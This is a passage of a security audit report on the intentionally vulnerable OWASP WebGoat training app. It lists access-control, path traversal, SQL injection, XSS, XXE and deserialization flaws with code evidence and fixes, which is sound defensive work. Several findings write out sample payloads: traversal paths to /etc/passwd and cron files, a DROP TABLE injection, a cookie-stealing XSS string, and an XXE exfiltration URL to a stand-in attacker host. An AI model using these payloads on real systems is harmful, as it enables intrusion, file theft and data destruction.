- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: `listUsers()` and `usersService()` return all users in the system with no check that the caller is an administrator (contrast with `usersFixed`, which does check `isAdmin()`). Any authenticated (or possibly anonymous) user can enumerate all accounts, including admin accounts, along with password hashes salted with the known constant `PASSWORD_SALT_SIMPLE`, enabling offline cracking and account takeover.

### [HIGH] Missing authorization on user creation allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: `addUser` accepts an attacker-controlled `User` object and persists it without any authentication/authorization check and without filtering fields. A non-admin can POST a JSON body with `admin: true` (mass assignment) to create an administrator account, or target the `users-admin-fix` endpoint that is otherwise admin-only, gaining full admin privileges.

### [LOW] Hardcoded password salts expose hash-salting scheme
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43,57,70`
- **CWE**: CWE-798
- **Evidence**:
```
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
.map(user -> new DisplayUser(user, PASSWORD_SALT_ADMIN))
```
- **Explanation**: Static, hardcoded salts (`PASSWORD_SALT_SIMPLE`, `PASSWORD_SALT_ADMIN`) are used for all users and are exposed via the user-listing responses. Identical salts across users combined with the known constant make offline dictionary/rainbow attacks against the returned hashes trivial.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation, so an attacker can craft a link like `/OpenRedirect/realRedirect?url=https://evil.example.com` that sends victims to an attacker-controlled site via a trusted 302 redirect. This enables phishing, credential harvesting, and abuse of the application's domain reputation (and can bypass URL-based filters that trust the origin domain).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via `fullName` parameter in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-43`
- **CWE**: CWE-22
- **Evidence**:
```
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The user-controlled `fullName` parameter is passed unsanitized to `execute()`, which uses it to build the destination file path for the uploaded file. An attacker can supply a value containing `../` sequences (e.g. `../../../../../etc/webgoat_pwned` or a path overwriting arbitrary files writable by the server process) to write the uploaded file outside the intended profile directory. This allows arbitrary file write/overwrite on the server, potentially leading to remote code execution (e.g., overwriting configuration or startup files). No canonicalization or filename validation is performed in this controller before delegating to the base class.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal via unsanitized `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is user-controlled and is used directly as the target filename without any canonicalization or validation. An attacker can supply `fullName = "../../../etc/webgoat-pwned"` (or on Windows `..\\..\\..\\`) to write arbitrary attacker-controlled bytes (`file.getBytes()`) to any location writable by the application process — e.g. overwriting configuration files, cron scripts, or application JARs — leading to remote code execution or persistent compromise. The `attemptWasMade`/`solvedIt` checks only affect the lesson feedback; they do not prevent the write, which happens at line 52-53 before any check.

### [MEDIUM] Path traversal via `username` in upload directory construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
```
- **Explanation**: `username` is concatenated into the directory path without validation. If the username value can be influenced by the client (e.g. via a registration flow or any endpoint that passes a user-supplied name rather than the authenticated principal), a value like `../../somewhere` escapes `webGoatHomeDirectory`, causing `deleteRecursively` (line 72) to delete arbitrary directories and files outside the intended upload area — a denial-of-service / destructive path traversal. Even when sourced from `@CurrentUsername`, no defense-in-depth sanitization exists, so any component that stores an attacker-chosen username propagates the traversal.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization (blacklist filter bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a naive blacklist removal of the literal string `"../"`. This is trivially bypassable: an attacker can submit `....//` or `..././` (which collapse back to `../` after the single replacement pass), URL-encoded variants if decoded downstream, or an absolute path such as `/etc/passwd` or `C:\Windows\...` depending on how the base class resolves the filename. A single non-recursive `replace` also fails against `..\/` on Windows-style separators. As a result, an attacker can write the uploaded file to arbitrary locations reachable from the server process (e.g., overwriting `.jsp` files, cron scripts, or SSH keys), leading to remote code execution or file overwrite. The correct fix is to normalize the path and verify it remains within the intended upload directory (canonicalization + `startsWith` check on the base directory), not to strip traversal sequences.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in image retrieval via URL-encoded `id` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker sends `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fetc%2fpasswd` — the raw query string contains neither `..` nor `/`, so the filter passes, while the decoded `id` becomes `../../etc/passwd`, which is concatenated into `new File(catPicturesDirectory, id + ".jpg")` and its contents are returned to the attacker (base64-encoded or, if the name matches, raw). This allows arbitrary file read on the server (e.g., private keys, configuration files, the `path-traversal-secret.jpg` placed in a parent directory). The check should validate the decoded value and canonicalize the resolved path against `catPicturesDirectory`.

### [LOW] Directory listing disclosure on missing picture
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the response body enumerates all files in the resolved parent directory. Combined with the traversal above (or even a benign nonexistent `id`), this leaks server filesystem structure and filenames to unauthenticated users, aiding further attacks.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (also CWE-409)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name is used directly to build the destination path without canonicalization or validation. An attacker uploads a zip containing an entry named `../../../../../../etc/cron.d/evil` (or e.g. `../../../.ssh/authorized_keys`, or a `.jsp` webshell in a webroot). `new File(dir, name)` resolves the `..` segments, so `Files.copy` writes attacker-controlled content to arbitrary locations on the server filesystem with the application's privileges, enabling remote code execution or overwrite of critical files.

### [MEDIUM] Path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and may contain path components (e.g. `../../evil.zip`). `Path.resolve` with an absolute or `..`-containing string escapes the temp directory, allowing the uploaded file to be written to an arbitrary path on the server (arbitrary file write/overwrite).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via unauthenticated, reversible cookie (cookie spoofing)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-103`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-565 (Reliance on Cookies without Validation and Integrity Checking)
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
  String cookieUsername;
  try {
    cookieUsername = EncDec.decode(cookieValue).toLowerCase();
  } catch (Exception e) {
    ...
  }
  if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
    }
```
- **Explanation**: The session cookie `spoof_auth` is the only authentication factor checked in `cookieLoginFlow`. Its value is produced by `EncDec.encode(username)`, a reversible encoding with no secret key, MAC, or server-side binding to a session. Any user who logs in as themselves (e.g. `webgoat`/`webgoat`) receives their cookie value in the response output (line 80), learns the encoding scheme, and can re-encode the value for the privileged user `tom`. Presenting that forged cookie to `/SpoofCookie/login` makes the server treat the attacker as `tom` (line 96-97) — a complete authentication/authorization bypass for the account. The cookie also lacks an `HttpOnly` flag (only `setSecure(true)` is set at line 76), making it readable by injected JavaScript, further easing theft and forgery.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Use of weak, reversible encoding instead of cryptography for cookie values
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" is only lowercase + string reversal + hex + Base64 — all fully reversible transformations with no secret key. The `SALT` is merely appended and reversed along with the value, so it is trivially recoverable by decoding any token (Base64-decode, hex-decode, reverse, strip suffix). An attacker can therefore forge arbitrary cookie values (e.g., impersonate another user by spoofing the session cookie this lesson protects) without ever knowing the server-side secret. Additionally, `SALT` is generated once per JVM at class load (line 16) and lowercasing the input (line 25) destroys case information, but the core issue is that no keyed cryptographic primitive (HMAC/MAC or encryption) is used, allowing cookie forgery/tampering.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. An attacker can inject arbitrary SQL (e.g., `Smith' UNION SELECT ... --`) to read data from other tables (`user_system_data`), bypass the lesson check, dump credentials, or trigger database errors. The `unionQueryChecker` only detects UNION usage for scoring purposes and does not sanitize input. A `PreparedStatement` with a bound parameter should be used instead. (Note: this is intentional in the WebGoat training app, but the code as shown is exploitable.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can inject arbitrary SQL (e.g., `%' UNION SELECT ... --` or `'; DROP TABLE access_log; --`), enabling data exfiltration from other tables or destruction of data — the lesson's own success condition (dropping `access_log`) demonstrates that full statement execution is possible. A `PreparedStatement` with a bound parameter should be used instead.

### [MEDIUM] Reflected XSS via unencoded exception message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw `SQLException` message (which can echo attacker-controlled input, e.g., a malformed injected payload containing HTML/JavaScript such as `<script>alert(1)</script>`) is embedded into the HTTP response without HTML encoding. The same pattern occurs at line 91 with the outer `Exception` handler. An attacker can craft a request whose injected SQL causes an error message containing script markup, which is then reflected and executed in the victim's browser (stored/reflected XSS in the lesson UI). Exception messages should be logged server-side and never reflected raw; output must be HTML-encoded.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL query while only `login_count` is parameterized. An attacker can supply `userid = ' OR '1'='1` (or a UNION/stacked payload) to bypass the WHERE clause and dump arbitrary rows from `user_data`, defeating the intended access control on the query. The PreparedStatement gives no protection because the injection happens before parameterization.

### [MEDIUM] Reflected XSS via unescaped user input in responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "Could not parse: "
        + login_count
        + " to a number"
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` (and the query string containing `userid`) is echoed back into the response without HTML encoding, and is deliberately concatenated with HTML (`<br>`), so it is rendered as markup. An attacker can craft a link with `login_count=<img src=x onerror=alert(document.cookie)>` to execute script in a victim's browser (session theft/defacement). The same unescaped echo occurs at lines 82, 90, 97, 104, and 114.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `name` and `auth_tan` come directly from the HTTP request and are concatenated into the SQL query. An attacker can inject e.g. `name=Smith'--` or a UNION/`' OR '1'='1` payload to bypass authentication of the query and dump arbitrary employee data (confidentiality breach of the whole table). Even though this is a training lesson, the endpoint is a live, exploitable SQLi on the running application; a `PreparedStatement` with bound parameters is the fix.

### [MEDIUM] Second-order SQL injection in logging function
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
...
statement.executeUpdate(logQuery);
```
- **Explanation**: The user-controlled `action` string (built from `name`/`auth_tan`) is interpolated into an INSERT statement. The apostrophe-stripping in `log()` (`action.replace('\'', '"')`) is an ineffective sanitizer — double quotes still break out in databases where `"` is an identifier/string delimiter (e.g. MySQL with ANSI mode, H2), and other metacharacters remain. An attacker can inject arbitrary SQL into the `access_log` insert (e.g. stacked statements where supported), corrupting or modifying database data. Use a `PreparedStatement` here too.

### [MEDIUM] Reflected XSS via unescaped database output and error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118` (also lines 89, 95)
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: Result-set values and raw exception messages are concatenated into HTML returned to the browser without encoding. An attacker who can control stored data (e.g. via the SQLi above inserting `<script>` payloads into `access_log`/`employees`) or who triggers an exception whose message echoes their input gets script execution in the victim's session (stored/reflected XSS). Output must be HTML-encoded (e.g. OWASP `Encode.forHtml`) before being placed in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL query and executed via `statement.execute()`. An attacker can inject arbitrary SQL (e.g., `name = ' OR 1=1 --` or stacked/`UNION` payloads depending on HSQLDB settings) to read, modify, or delete data in the database. Even though this is an intentionally vulnerable lesson endpoint, the injection is real and exploitable by any authenticated user hitting `/SqlInjection/attack9`, allowing unauthorized modification of employee salary data (the lesson's own goal) and potential data exfiltration via UNION-based injection. Parameterized `PreparedStatement` would eliminate it.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe deserialization of user-controlled XML via XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw, attacker-controlled `payload` request parameter is deserialized by XStream with no security framework configured (no `XStream.addPermission`/`allowTypes` restrictions). XStream's default behavior instantiates arbitrary classes from the XML, enabling known gadget-chain remote code execution (e.g., CVE-2013-7285 style `dynamic-proxy`/`EventHandler` payloads, or `ProcessBuilder`-based gadgets depending on the XStream version on the classpath). An attacker POSTs a crafted XML document to `/VulnerableComponents/attack1` and achieves arbitrary command execution on the server. The string sanitization at lines 34–40 (removing `+`, `\r`, `\n`, etc.) provides no protection, as it does not block any deserialization gadget constructs. Even though this is an intentionally vulnerable lesson, the endpoint is a live, exploitable RCE in the deployed application.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS — user input echoed unescaped into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string and returned in the response body (`output(cart.toString())`) without any HTML encoding or output escaping. A victim who follows a crafted link such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<script>alert(document.cookie)</script>&field2=x` will have the injected script executed in the context of the application origin, allowing cookie/session theft or actions performed as the victim. The `XSS_PATTERN` check is only a lesson-completion heuristic (it merely decides success/failure feedback) and does not sanitize or block the payload — any input, including script tags not matching that exact pattern, is reflected unescaped.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled XML document in the request body and parses it with `parseXml(commentStr, false)`. The `false` flag disables secure processing (i.e., external entities/DTDs are not disabled), so an attacker can submit XML containing an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///...">`) that is resolved by the parser. This is a blind XXE: the parsed content is not returned directly, but the attacker can exfiltrate local files (such as the per-user `secret.txt` written under `webGoatHomeDirectory/XXE/<username>/`) to an external server via an out-of-band entity (e.g., referencing `http://attacker/?data=...` or a parameter-entity DTD fetch through WebWolf). Impact: arbitrary local file read from the server, and potential SSRF to internal endpoints.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection controlled by runtime flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: The XML parser's protections against external DTD/schema access are only applied when the `securityEnabled` flag is true. When the caller passes `false` (as the lesson does), the `XMLInputFactory` is left with default settings, allowing DTD processing. An attacker who controls the `xml` string can supply a payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>` to read local files, or use `http://` entities for SSRF/internal network probing. The parsed entity content is reflected back in the returned `Comment`, enabling direct exfiltration of file contents. Additionally, no `SUPPORT_DTD(false)` is set even in the "secure" branch, so the hardening depends entirely on a single toggle that is trivially disabled — a fragile configuration that easily regresses into an exploitable XXE in production code paths.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-supplied XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw request body is parsed as XML with the `secureProcessing` flag explicitly set to `false` (the `false` argument to `parseXml`). Unless the parser inside `CommentsCache` independently disables DTDs/external entities, an attacker can submit a `Content-Type: application/xml` request containing a DOCTYPE with external entities (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files, perform SSRF against internal services, or cause denial of service via entity expansion ("billion laughs"). The parsed entity content is reflected back in the comment text and the lesson's response, enabling direct exfiltration. Note: this is an intentionally vulnerable WebGoat lesson endpoint, but as shipped the XXE is real and exploitable by any authenticated user.

### [LOW] Verbose exception stack trace returned in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: The full stack trace of any parsing exception is embedded in the response output. This leaks internal implementation details (class names, file paths, library versions) to the client, aiding further attacks.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-controlled XML body (`consumes = ALL_VALUE`) and parses it with external entity processing enabled (the `false` flag disables the secure/XXE-safe parsing mode, as confirmed by the lesson's own DTD at lines 83–88 referencing `file:` and `http://` entities). An attacker can POST a document containing a DOCTYPE with external entities to read local files (e.g. `file:///etc/passwd`) via the parsed content, or perform blind out-of-band exfiltration/SSRF by referencing `http://` entities. Impact: local file disclosure and server-side request forgery from the application server. (Note: this is an intentionally vulnerable WebGoat lesson endpoint, but the weakness is real and exploitable in the running application.)

### [LOW] Verbose exception stack trace returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Full stack traces (including internal class names, file paths, and library versions) are returned in the HTTP response body on any parsing failure, aiding attacker reconnaissance of the server internals.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is client-controlled and may contain `../` segments (e.g. `../../otheruser/shell.jsp` or `../../../../etc/cron.d/pwn`). `Path.resolve` does not normalize or confine the result to `destinationDir`, so an authenticated attacker can write (and, via `Files.deleteIfExists`, delete) arbitrary files outside their per-user upload directory, anywhere the process has write access — leading to code execution (e.g. overwriting webapp resources or startup scripts) and destruction of arbitrary files. The filename should be sanitized with `StringUtils.cleanPath`/`getFilename()` and the resolved path verified to start with the destination directory.

### [MEDIUM] Reflected XSS via `uploadSuccess` request parameter
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:112-114`
- **CWE**: CWE-79
- **Evidence**:
```
var uploadMessage = request.getParameter("uploadSuccess");
if (StringUtils.hasText(uploadMessage)) {
  modelAndView.addObject("uploadSuccess", uploadMessage);
```
- **Explanation**: The raw, attacker-controlled `uploadSuccess` query parameter is placed into the model and rendered by the `files` view. Unless the template explicitly escapes it, a link like `/files?uploadSuccess=<script>...</script>` executes script in the victim's browser (session theft/defacement). The value should be constrained to the known constants or output-escaped in the template.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Stored XSS via unauthenticated static file serving of user-uploaded content
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-79
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler serves every file from the file-server directory (where users can upload arbitrary files, e.g. via WebWolf's mail/file upload endpoints) directly as static resources. Uploaded HTML/SVG files are served and rendered by the browser under the WebWolf origin, so an attacker can upload an HTML file containing JavaScript and get any victim who visits the `/files/<name>.html` URL to execute script in the WebWolf context (session theft/cookie access for that origin). No content-type restrictions, `Content-Disposition: attachment`, or CSP are applied to these served files.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing; user passwords are stored and matched in plaintext. Any database read access (SQLi, backup leak, log exposure) directly reveals credentials, and users reusing passwords are compromised elsewhere. Impact: credential disclosure and trivially weak authentication.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, an attacker can craft a page that submits authenticated state-changing requests (e.g., POST `/files`, `/requests`, password changes) on behalf of a logged-in victim via their session cookie. Impact: unauthorized actions performed in the victim's context.

### [MEDIUM] Unauthenticated file upload/retrieval endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone can POST files to `/files` and read uploaded files via GET `/files/**` and `/fileupload/**` without authentication. This turns WebWolf into an open file drop: attackers can host malicious content (phishing payloads served from a trusted origin), store illegal content, or enumerate other users' uploaded files if filenames are guessable. Impact: abuse as anonymous file hosting and potential exposure of other users' data.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator endpoints expose environment and configuration (potential secret disclosure)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing `env` and `configprops` over the web discloses configuration details, including datasource URLs, keystore paths, and any secrets not sanitized. Combined with `show-details=always` for health, an attacker with network access can fingerprint the application and retrieve sensitive configuration values.

### [LOW] Verbose error pages disclose stack traces
